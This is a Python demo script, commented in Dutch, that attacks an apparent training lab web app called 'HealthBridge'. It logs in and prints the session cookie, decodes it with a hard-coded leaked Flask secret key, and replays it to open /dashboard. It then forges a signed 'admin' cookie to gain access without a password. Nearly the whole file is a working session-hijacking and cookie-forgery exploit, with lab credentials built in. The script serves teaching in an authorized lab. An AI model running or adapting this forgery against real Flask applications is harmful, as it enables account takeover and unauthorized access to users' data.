#!/usr/bin/env python3
"""
session_demo.py — Flask session hijacking & forgery demo (HealthBridge-lab)
===========================================================================
Toont in vier stappen het verschil tussen een sessie STELEN en een sessie
VERVALSEN, en bewijst beide door /dashboard te openen zonder wachtwoord.

Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.

Gebruik:
  python session_demo.py --url http://localhost:8080
  python session_demo.py --url http://localhost:8080 --user dr.peeters --forge-as admin
"""
import argparse
import requests
from flask import Flask
from flask.sessions import SecureCookieSessionInterface


def serializer(secret: str):
    app = Flask(__name__)
    app.secret_key = secret
    return SecureCookieSessionInterface().get_signing_serializer(app)


def reuse(base: str, cookie: str) -> tuple[bool, str]:
    """Open /dashboard met enkel een session-cookie (geen login)."""
    s = requests.Session()
    s.cookies.set("session", cookie)
    r = s.get(f"{base}/dashboard", allow_redirects=False, timeout=20)
    ok = r.status_code == 200 and "Welkom terug," in r.text
    who = r.text.split("Welkom terug,", 1)[1].split("<", 1)[0].strip() if ok else "-"
    return ok, who


def main():
    ap = argparse.ArgumentParser(description="Flask session hijacking & forgery demo")
    ap.add_argument("--url", default="http://localhost:8080")
    ap.add_argument("--user", default="dr.peeters", help="account om mee in te loggen")
    ap.add_argument("--password", default="Peeters!456")
    ap.add_argument("--forge-as", default="admin", help="account om naartoe te forgen")
    ap.add_argument("--secret", default="healthbridge2024", help="gelekt Flask secret")
    a = ap.parse_args()

    print(f"\n=== HealthBridge session-demo tegen {a.url} ===\n")

    # 1) Normale login -> session-cookie ophalen
    s = requests.Session()
    s.post(f"{a.url}/login", data={"username": a.user, "password": a.password}, timeout=20)
    cookie = s.cookies.get("session")
    print(f"[1] STELEN — cookie van '{a.user}':")
    print(f"    session = {cookie}\n")

    # 2) Cookie decoderen
    ser = serializer(a.secret)
    print(f"[2] DECODEREN — inhoud: {ser.loads(cookie)}\n")

    # 3) Cookie hergebruiken in verse sessie
    ok, who = reuse(a.url, cookie)
    print(f"[3] HERGEBRUIK — /dashboard zonder login: "
          f"{'GESLAAGD' if ok else 'mislukt'} (als: {who})\n")

    # 4) Session forgery: nieuwe cookie voor een ander account
    forged = ser.dumps({"user": a.forge_as})
    ok2, who2 = reuse(a.url, forged)
    print(f"[4] FORGEN — zelfgemaakte cookie voor '{a.forge_as}':")
    print(f"    session = {forged[:60]}...")
    print(f"    /dashboard: {'GESLAAGD' if ok2 else 'mislukt'} (als: {who2})")
    if ok2:
        print(f"\n    [+] Ingelogd als '{a.forge_as}' zonder ooit het wachtwoord te kennen.")
    print()


if __name__ == "__main__":
    main()
